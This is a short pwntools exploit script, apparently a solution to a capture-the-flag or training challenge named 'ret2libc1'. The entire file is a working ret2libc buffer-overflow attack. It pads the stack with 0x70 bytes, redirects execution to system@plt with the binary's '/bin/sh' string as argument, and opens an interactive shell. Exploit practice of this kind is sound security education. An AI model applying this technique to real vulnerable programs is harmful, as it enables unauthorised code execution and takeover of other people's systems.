from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc1')
system_plt = elf.plt['system']
binsh = next(elf.search(b'/bin/sh'))

offset = 0x70

p = process('./ret2libc1')
payload = flat([
    b'A' * offset,
    system_plt,
    0xdeadbeef,
    binsh,
])
p.sendline(payload)
p.interactive()